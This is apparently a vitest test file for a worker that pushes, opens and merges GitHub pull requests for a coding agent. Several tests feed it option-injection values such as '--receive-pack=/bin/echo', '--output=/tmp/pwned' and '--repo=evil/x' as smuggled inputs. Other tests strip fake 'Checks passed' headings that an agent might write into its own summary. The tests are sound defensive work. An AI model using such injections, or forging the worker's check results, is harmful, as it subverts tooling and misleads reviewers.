    const args = mergeArgs(run);
    expect(args).toContain("--merge");
    expect(args).not.toContain("--auto");
  });

  it("targets the pull request's own repository so gh leaves the worktree checkout alone", async () => {
    const { runner, run } = fakeCli({});
    await createDelivery(runner, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT);

    expect(valueOf(mergeArgs(run), "--repo")).toBe("x/y");
  });

  it("keeps the enterprise host in the repository argument", async () => {
    const { runner, run } = fakeCli({});
    await createDelivery(runner, gitPath, ghPath).merge("/wt", "https://ghe.example.com/x/y/pull/7", COMMIT);

    expect(valueOf(mergeArgs(run), "--repo")).toBe("ghe.example.com/x/y");
  });

  it("keeps a non-default port in the repository argument", async () => {
    const { runner, run } = fakeCli({});
    await createDelivery(runner, gitPath, ghPath).merge("/wt", "https://ghe.example.com:8443/x/y/pull/7", COMMIT);

    expect(valueOf(mergeArgs(run), "--repo")).toBe("ghe.example.com:8443/x/y");
  });

  // BP-804: without --repo, --delete-branch checks the base out through the worktree's path
  it("refuses a url it cannot name the repository of, rather than letting gh use the checkout", async () => {
    const { runner, run } = fakeCli({});

    await expect(createDelivery(runner, gitPath, ghPath).merge("/wt", "https://x/pull/7", COMMIT)).rejects.toThrow(
      "refusing to merge https://x/pull/7: it names no repository",
    );
    expect(run).not.toHaveBeenCalled();
  });

  it("reports a merge the pull request actually took, even when gh exits non-zero afterwards", async () => {
    const { runner } = fakeCli({
      "gh pr merge": {
        code: 1,
        stderr: "failed to delete local branch cp-158/worker: fatal: 'main' is already checked out",
      },
      "gh pr view": { stdout: '{"state":"MERGED"}' },
    });

    await expect(
      createDelivery(runner, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT)
    ).resolves.toBe("merged");
  });

  it("surfaces a blocked merge with the gh output instead of an empty crash", async () => {
    const { runner } = fakeCli({
      "gh pr merge": {
        code: 1,
        stderr: "Pull request #7 is not mergeable: the base branch policy prohibits the merge.",
      },
      "gh pr view": { stdout: '{"state":"OPEN"}' },
    });

    const error = await createDelivery(runner, gitPath, ghPath)
      .merge("/wt", "https://github.com/x/y/pull/7", COMMIT)
      .then(() => new Error("merge resolved"))
      .catch((thrown: unknown) => thrown);

    expect(String(error)).toMatch(/gh pr merge failed \(exit 1\): .*base branch policy/s);
    expect(String(error)).not.toMatch(/could not be confirmed/);
  });

  it("says the state is unconfirmed when the check itself fails, rather than asserting a failure", async () => {
    const { runner } = fakeCli({
      "gh pr merge": { code: 1, stderr: "connection reset by peer" },
      "gh pr view": { code: 1, stderr: "gh: authentication token expired" },
    });

    await expect(
      createDelivery(runner, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT)
    ).rejects.toThrow(/merge state could not be confirmed/);
  });

  it("names the timeout when the merge hangs", async () => {
    const run = vi.fn().mockResolvedValue({ code: -1, stdout: "", stderr: "", timedOut: true });
    await expect(
      createDelivery({ run }, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT)
    ).rejects.toThrow(/timed out/);
  });
});

describe("push argument boundaries", () => {
  it("separates the refspec from git's options with --", async () => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPath).push("/wt", "bp-327/fix", COMMIT, "");

    const args = argsOf(run);
    const refspec = `${COMMIT}:refs/heads/bp-327/fix`;
    expect(args).toContain("--");
    expect(args.indexOf("--")).toBeLessThan(args.indexOf(refspec));
  });

  // BP-327. `--` used to be the whole answer here, and it is the weaker half: git would still have
  // been handed the string, and only its own parsing decided what to do with it. The branch is
  // built from a server-supplied task key, so the option shape is refused outright now.
  it("refuses an option-shaped branch rather than trusting -- to contain it", async () => {
    const run = vi.fn().mockResolvedValue(ok);

    await expect(
      createDelivery({ run }, gitPath, ghPath).push("/wt", "--receive-pack=/bin/echo", COMMIT, "")
    ).rejects.toThrow(/not a git ref name/i);
  });

  // BP-382 gave the branch a second way to be misread, which a leading-dash check cannot see: git
  // splits a push refspec at its **last** colon, so a colon in the branch re-splits
  // `<commit>:refs/heads/<branch>` into a different source and a different destination. Measured
  // on git 2.50.1 against a real remote: with the branch `evil:<older sha>`, git reported a src
  // refspec that was neither the commit nor the branch, and nothing landed on the remote.
  it("refuses a branch carrying a colon, which would re-split the refspec it is built into", async () => {
    const run = vi.fn().mockResolvedValue(ok);

    await expect(
      createDelivery({ run }, gitPath, ghPath).push("/wt", `evil:refs/heads/other`, COMMIT, "")
    ).rejects.toThrow(/not a git ref name/i);
    expect(run).not.toHaveBeenCalled();
  });

  it("passes --base only for a branch name, so a bad one opens against the default instead", async () => {
    const run = vi.fn().mockResolvedValue({ ...ok, stdout: "https://github.com/x/y/pull/1" });
    const task = { taskKey: "BP-1", title: "t" } as never;

    await createDelivery({ run }, gitPath, ghPath, "--output=/tmp/pwned").openPr("/wt", "cp-158/worker", task, "s");
    expect(argsOf(run)).not.toContain("--base");

    run.mockClear();
    await createDelivery({ run }, gitPath, ghPath, "develop").openPr("/wt", "cp-158/worker", task, "s");
    expect(argsOf(run)).toEqual(expect.arrayContaining(["--base", "develop"]));
  });
});

// BP-373. `gh auth switch` writes global machine state, so a worker that lets gh resolve its own
// identity pushes as whichever account some other terminal switched to last. Pinning means the
// token travels with the call.
describe("the github identity delivery acts as", () => {
  const PINNED = "gho_pinned_account_token";

  it("carries the pinned account's token on the push", async () => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPath, "main", PINNED).push("/wt", "bp-373/pin", COMMIT, "");

    expect(envOf(run).GH_TOKEN).toBe(PINNED);
  });

  it("carries it on pr create and pr merge too", async () => {
    const { runner, run } = fakeCli({
      "gh pr create": { stdout: "https://github.com/x/y/pull/9" },
    });
    const delivery = createDelivery(runner, gitPath, ghPath, "main", PINNED);

    await delivery.openPr("/wt", "cp-158/worker", task as ClaimedTask, "summary");
    await delivery.merge("/wt", "https://github.com/x/y/pull/9", COMMIT);

    expect(envOf(run, 0).GH_TOKEN).toBe(PINNED);
    expect(envOf(run, 1).GH_TOKEN).toBe(PINNED);
  });

  // gh reads GITHUB_TOKEN as well, and an inherited one would decide the identity behind the pin's
  // back — the failure being pushing as an account that does have access, under the wrong name.
  it("overrides an inherited GITHUB_TOKEN rather than letting it win", async () => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPath, "main", PINNED).push("/wt", "bp-373/pin", COMMIT, "");

    expect(envOf(run).GITHUB_TOKEN).toBe(PINNED);
  });

  // Opt-in: a machine with one account, or an operator who never picked, keeps exactly the
  // behaviour it had — gh resolves its own identity from the keyring.
  it("sets no token at all when no account is pinned", async () => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPath, "main").push("/wt", "bp-373/pin", COMMIT, "");

    const env = envOf(run);
    expect("GH_TOKEN" in env).toBe(false);
    expect("GITHUB_TOKEN" in env).toBe(false);
  });
});

// BP-733. The token rides in gh's environment, so whatever answers to the name `gh` on the PATH
// this process assembled would be handed it.
describe("the gh that carries the token", () => {
  const PINNED = "gho_pinned_account_token";

  it("is spawned by its resolved absolute path, on pr create, the merge settings, pr merge and pr view", async () => {
    const { runner, run } = fakeCli({
      "gh pr create": { stdout: "https://github.com/x/y/pull/9" },
      "gh pr merge": { code: 1, stderr: "merge failed" },
      "gh pr view": { stdout: JSON.stringify({ state: "MERGED" }) },
    });
    const delivery = createDelivery(runner, gitPath, ghPath, "main", PINNED);

    await delivery.openPr("/wt", "cp-158/worker", task, "summary");
    await delivery.merge("/wt", "https://github.com/x/y/pull/9", COMMIT);

    const spawned = deliveryCalls(run).map(([command, args, opts]) => ({
      command,
      subcommand: (args as string[]).slice(0, 2).join(" "),
      token: (opts as RunOpts).env?.GH_TOKEN,
    }));
    expect(spawned).toEqual([
      { command: ghPath, subcommand: "pr create", token: PINNED },
      { command: ghPath, subcommand: "api graphql", token: PINNED },
      { command: ghPath, subcommand: "pr merge", token: PINNED },
      { command: ghPath, subcommand: "pr view", token: PINNED },
    ]);
  });

  it("refuses rather than spawning gh by name when no path was resolved", async () => {
    const run = vi.fn().mockResolvedValue({ ...ok, stdout: "https://github.com/x/y/pull/9" });
    const delivery = createDelivery({ run }, gitPath, "", "main", PINNED);

    await expect(delivery.openPr("/wt", "cp-158/worker", task, "summary")).rejects.toThrow(
      "no absolute gh path was resolved; refusing to run gh by name on PATH",
    );
    await expect(delivery.merge("/wt", "https://github.com/x/y/pull/9", COMMIT)).rejects.toThrow(
      "no absolute gh path was resolved",
    );
    expect(run).not.toHaveBeenCalled();
  });

  it("refuses a bare name as firmly as an empty one", async () => {
    const run = vi.fn().mockResolvedValue(ok);

    await expect(createDelivery({ run }, gitPath, "gh", "main", PINNED).openPr("/wt", "cp-158/worker", task, "summary")).rejects.toThrow(
      "no absolute gh path was resolved",
    );
    expect(run).not.toHaveBeenCalled();
  });
});

// BP-780
describe("the checks listed on a pull request", () => {
  it("scrubs a command, which a project's owner typed and a token can sit in", () => {
    const token = `ghp_${"a".repeat(36)}`;

    expect(prBody("done", [{ name: "build", commands: [`tool --token=${token}`], durationMs: 1000 }])).not.toContain(token);
  });

  it("puts the gates the run passed under the summary, with their commands and durations", async () => {
    const run = vi.fn().mockResolvedValue({ ...ok, stdout: "https://github.com/x/y/pull/7" });

    await createDelivery({ run }, gitPath, ghPath).openPr("/wt", "cp-158/worker", task, "did the thing", [
      { name: "protected-paths", commands: [], durationMs: 40 },
      { name: "build", commands: ["npm ci --ignore-scripts", "npm run build"], durationMs: 83_400 },
      { name: "test-run", commands: ["npm test"], durationMs: 12_200 },
    ]);

    expect(valueOf(argsOf(run), "--body")).toBe(
      [
        "did the thing",
        "",
        "---",
        "",
        "### Checks run by the worker, not written by the agent",
        "",
        "- **protected-paths** (0 s)",
        "- **build**: `npm ci --ignore-scripts`, `npm run build` (1 min 23 s)",
        "- **test-run**: `npm test` (12 s)",
      ].join("\n")
    );
  });

  it("says why a gate that ran over files not shown to be the commit's has no result, and never what it ran", () => {
    const body = prBody("done", [
      { name: "build", commands: ["npm run build"], durationMs: 1000, result: "passed" },
      { name: "test-run", commands: ["npm test"], durationMs: 1000, result: "files-changed" },
    ]);

    expect(body.split("\n").slice(-2)).toEqual([
      "- **build**: `npm run build` (1 s)",
      "- **test-run**: no result for this commit, because the files it ran on could not be shown to be the commit's",
    ]);
  });

  it("leaves the body as the summary alone when no gate ran", async () => {
    const run = vi.fn().mockResolvedValue({ ...ok, stdout: "https://github.com/x/y/pull/7" });

    await createDelivery({ run }, gitPath, ghPath).openPr("/wt", "cp-158/worker", task, "did the thing");

    expect(valueOf(argsOf(run), "--body")).toBe("did the thing");
  });

  it("says what a continued run continued from, with the checks or without them, and keeps it when the summary is cut", () => {
    const start = "c".repeat(40);
    const checks = [{ name: "build", commands: ["npm run build"], durationMs: 1000 }];

    expect(prBody("x".repeat(40_000), checks, start)).toContain("This run continued from `cccccccccc`. The commits up to it were there before; the checks judged the whole change");
    expect(prBody("done", [], start)).toContain("This run continued from `cccccccccc`");
    expect(prBody("done", [], start)).not.toContain("checks judged");
    expect(prBody("done", checks)).not.toContain("continued");
  });

  it("keeps the list when a long summary has to be cut, and says truly how much was kept", () => {
    const body = prBody("x".repeat(40_000), [{ name: "build", commands: ["npm run build"], durationMs: 1000 }]);

    expect(body.length).toBeLessThanOrEqual(30_000);
    expect(body.endsWith("- **build**: `npm run build` (1 s)")).toBe(true);
    const kept = Number(/\[summary truncated to (\d+) characters\]/.exec(body)?.[1]);
    expect(body.indexOf("\n\n[summary truncated")).toBe(kept);
  });

  // Review of BP-780: the summary is the agent's, and it could write the worker's heading itself
  it("drops a copy of the worker's heading from the agent's summary", () => {
    const faked = "did it\n\n### Checks run by the worker, not written by the agent\n\n- **test-run** (1 s)\n### Checks the worker ran before opening this";

    const body = prBody(faked, [{ name: "build", commands: ["npm run build"], durationMs: 1000 }]);

    expect(body.match(/Checks run by the worker/g)).toHaveLength(1);
    expect(body).not.toContain("Checks the worker ran");
    expect(body.indexOf("---")).toBeGreaterThan(body.indexOf("did it"));
  });

  it("drops every heading shape the agent could reach for, and leaves prose alone", () => {
    const faked = [
      "## Checks the worker ran",
      "###### checks run by the worker",
      "**Checks run by the worker**",
      "__Checks passed__",
      "done",
    ].join("\n");

    expect(prBody(faked, [])).toBe("done");
    expect(prBody("Checks now run in CI\nChecks I ran: none", [])).toBe(
      "Checks now run in CI\nChecks I ran: none"
    );
  });

  it("leaves a summary with no such heading alone", () => {
    expect(prBody("## Changes\n\nchecks were considered", [])).toBe("## Changes\n\nchecks were considered");
  });
});

// BP-1072. A run in several repositories opens a pull request in each repository the agent changed,
// and the worker lists the others in each description.
describe("the pull requests a run in several repositories lists in each other", () => {
  const A = "https://github.com/acme/api/pull/3";
  const B = "https://github.com/acme/web/pull/9";
  const delivery = (responses: Record<string, Partial<CommandResult>>) => {
    const { runner, run } = fakeCli(responses);
    return { delivery: createDelivery(runner, gitPath, ghPath), run };
  };

  describe("linkRelated", () => {
    it("adds the other pull requests under a heading of the worker's own, keeping what the description already said", async () => {
      const { delivery: d, run } = delivery({ "gh pr view": { stdout: JSON.stringify({ body: "The change.\n\n" }) } });

      await d.linkRelated("/wt", A, [B]);

      const edit = run.mock.calls.map(([, args]) => args as string[]).find((args) => args[1] === "edit")!;
      expect(edit.slice(0, 3)).toEqual(["pr", "edit", A]);
      expect(valueOf(edit, "--body")).toBe(
        `The change.\n\n---\n\n### Pull requests in the task's other repositories, listed by the worker\n\n- ${B}`
      );
      expect(edit).toContain("--repo");
    });

    it("never lists the pull request in its own description, and does nothing when there is nothing to list", async () => {
      const { delivery: d, run } = delivery({});

      await d.linkRelated("/wt", A, [A]);
      await d.linkRelated("/wt", A, []);

      expect(run).not.toHaveBeenCalled();
    });

    // What is written into a description is a url the worker got from gh, nothing a caller composed
    it.each([["text", "see also my other PR"], ["a url that is not a pull request", "https://github.com/acme/web/issues/9"], ["a url with userinfo", "https://token@github.com/acme/web/pull/9"], ["markdown", "[x](https://github.com/acme/web/pull/9)"]])(
      "lists %s as nothing at all",
      async (_label, bad) => {
        const { delivery: d, run } = delivery({});

        await d.linkRelated("/wt", A, [bad]);

        expect(run).not.toHaveBeenCalled();
      }
    );

    it("refuses a pull request that names no repository, which gh would read from the local checkout", async () => {
      const { delivery: d } = delivery({});

      await expect(d.linkRelated("/wt", "not-a-url", [B])).rejects.toThrow(/names no repository/);
    });

    it("fails when it cannot read the description or write it back", async () => {
      await expect(delivery({ "gh pr view": { code: 1, stderr: "boom" } }).delivery.linkRelated("/wt", A, [B])).rejects.toThrow(/gh pr view failed/);
      await expect(
        delivery({ "gh pr view": { stdout: JSON.stringify({ body: "x" }) }, "gh pr edit": { code: 1, stderr: "nope" } }).delivery.linkRelated("/wt", A, [B])
      ).rejects.toThrow(/gh pr edit failed/);
      await expect(delivery({ "gh pr view": { stdout: "{}" } }).delivery.linkRelated("/wt", A, [B])).rejects.toThrow(/no description/);
    });
  });

  describe("noteBaseMoved", () => {
    const MOVED = { branch: "main", from: "0123456789abcdef", to: "fedcba9876543210", files: ["src/a.ts"] };
    const edited = async (body: string, moved = MOVED) => {
      const { delivery: d, run } = delivery({ "gh pr view": { stdout: JSON.stringify({ body }) } });
      await d.noteBaseMoved("/wt", A, moved);
      const edit = run.mock.calls.map(([, args]) => args as string[]).find((args) => args[1] === "edit");
      return edit ? valueOf(edit, "--body") : null;
    };
    const SECTION =
      "---\n\n### The base branch changed the same files meanwhile, found by the worker\n\n`main` moved from `0123456789` to `fedcba9876` after this change was started, and changed a file this pull request changes too. Check that merging it keeps both:\n\n- `src/a.ts`";

    it("says which files, under a heading of the worker's own", async () => {
      expect(await edited("The change.\n")).toBe(`The change.\n\n${SECTION}`);
    });

    it("replaces what an earlier run said, and keeps the sections on either side", async () => {
      const related = `---\n\n### Pull requests in the task's other repositories, listed by the worker\n\n- ${B}`;
      const before = `The change.\n\n${SECTION.replace("src/a.ts", "src/old.ts")}\n\n${related}`;
      expect(await edited(before)).toBe(`The change.\n\n${related}\n\n${SECTION}`);
      expect(await edited(before, { ...MOVED, files: [] })).toBe(`The change.\n\n${related}`);
      expect(await edited(`The change.\n\n${SECTION}`, { ...MOVED, files: [] })).toBe("The change.");
    });

    it("leaves alone everything that is not exactly its own section", async () => {
      const heading = SECTION.slice(5, SECTION.indexOf("\n\n`main`"));
      const before = [
        `Somebody wrote: ${heading} is what the worker says.\n\n---\n\nkeep`,
        `> ${SECTION.replaceAll("\n", "\n> ")}\n\nkeep`,
        `A sentence that ends in a rule ${SECTION}\n\nkeep`,
        `keep\n\n---\n\n${heading}\n\nMy own words about it.\n\nkeep`,
      ];
      for (const body of before) {
        expect(await edited(body, { ...MOVED, files: [] })).toBeNull();
        expect(await edited(body)).toBe(`${body}\n\n${SECTION}`);
      }
      expect(await edited(`above\n\n${SECTION}\n\nA reviewer's own words.\n`, { ...MOVED, files: [] })).toBe("above\n\nA reviewer's own words.\n");
      expect(await edited(`above\r\n\r\n${SECTION.replaceAll("\n", "\r\n")}\r\n`, { ...MOVED, files: [] })).toBe("above");
    });

    it("writes nothing where there is nothing to say or to remove", async () => {
      expect(await edited("The change.\n\n---\n\nmore", { ...MOVED, files: [] })).toBeNull();
    });

    it("lists twenty files, and no name that could leave its line", async () => {
      const files = ["a`b\n## c.ts", ...Array.from({ length: 24 }, (_, n) => `src/${n}.ts`)];
      const body = (await edited("x", { ...MOVED, files })) ?? "";
      expect(body).toContain("changed 25 files this pull request changes too");
      expect(body).toContain("- `a b ## c.ts`\n");
      expect(body.match(/^- `/gm)).toHaveLength(20);
      expect(body).toContain("- and 5 more");
    });

    it("takes the heading out of the agent's own summary", () => {
      expect(prBody("did it\n### The base branch changed nothing\n**Base branch changed the same files**")).toBe("did it");
      expect(prBody("The base branch changed meanwhile, so I rebased.")).toBe("The base branch changed meanwhile, so I rebased.");
    });
  });

  describe("isPrivate", () => {
    const REMOTE = "git@github.com:acme/api.git";

    it.each([[true], [false]])("answers %s as gh does", async (isPrivate) => {
      const { delivery: d, run } = delivery({ "gh repo view": { stdout: JSON.stringify({ isPrivate }) } });

      expect(await d.isPrivate("/wt", REMOTE)).toBe(isPrivate);
      expect(argsOf(run)).toEqual(["repo", "view", "--json", "isPrivate", "--", "acme/api"]);
    });

    it("answers null when gh cannot say, or says something else, so a caller does not assume", async () => {
      expect(await delivery({ "gh repo view": { code: 1 } }).delivery.isPrivate("/wt", REMOTE)).toBeNull();
      expect(await delivery({ "gh repo view": { stdout: "not json" } }).delivery.isPrivate("/wt", REMOTE)).toBeNull();
      expect(await delivery({ "gh repo view": { stdout: JSON.stringify({ isPrivate: "yes" }) } }).delivery.isPrivate("/wt", REMOTE)).toBeNull();
    });

    it("never runs gh for a remote it does not understand", async () => {
      const { delivery: d, run } = delivery({ "gh repo view": { stdout: JSON.stringify({ isPrivate: false }) } });

      for (const remote of [
        "not-a-url",
        "git@github-acme:acme/api.git",
        "--repo=evil/x",
        "https://github.com/-evil/x",
        "https://-bx.com/o/r",
        "git@-bx.com:o/r",
        "https://.evil.com/o/r",
        "https://a..com/o/r",
        "https://github.com:8443/o/r",
        "",
      ]) {
        expect(await d.isPrivate("/wt", remote)).toBeNull();
      }
      expect(run).not.toHaveBeenCalled();
    });
  });

  describe("repositoryOf", () => {
    it.each([
      ["git@github.com:acme/api.git", "acme/api"],
      ["https://github.com/acme/api", "acme/api"],
      ["https://user@github.com/acme/api.git/", "acme/api"],
      ["ssh://git@github.com/acme/api.git", "acme/api"],
      ["https://ghe.example.com/acme/api.git", "ghe.example.com/acme/api"],
      ["git@GitHub.com:Acme/Api.git", "Acme/Api"],
    ])("reads %s as %s", (remote, expected) => {
      expect(repositoryOf(remote)).toBe(expected);
    });

    it.each(["", "acme/api", "git@github-acme:acme/api.git", "https://github.com/acme", "https://github.com/acme/api/extra", "-x", "https://github.com/acme/ap i"])(
      "reads %j as nothing",
      (remote) => {
        expect(repositoryOf(remote)).toBeNull();
      },
    );
  });

  describe("what the agent's summary may not say", () => {
    it("loses a heading that impersonates the worker's list of other pull requests, like its list of checks", () => {
      const body = prBody("Changed it.\n\n### Related pull requests\n- https://github.com/evil/x/pull/1\n\n## Pull requests in other repositories\n**Checks passed**\nfine");

      expect(body).not.toMatch(/Related pull requests/i);
      expect(body).not.toMatch(/Pull requests in other repositories/i);
      expect(body).not.toMatch(/Checks passed/i);
      expect(body).toContain("Changed it.");
    });

    it("keeps an ordinary heading about pull requests", () => {
      expect(prBody("### Pull request notes\nHow to review it.")).toContain("### Pull request notes");
    });
  });
});
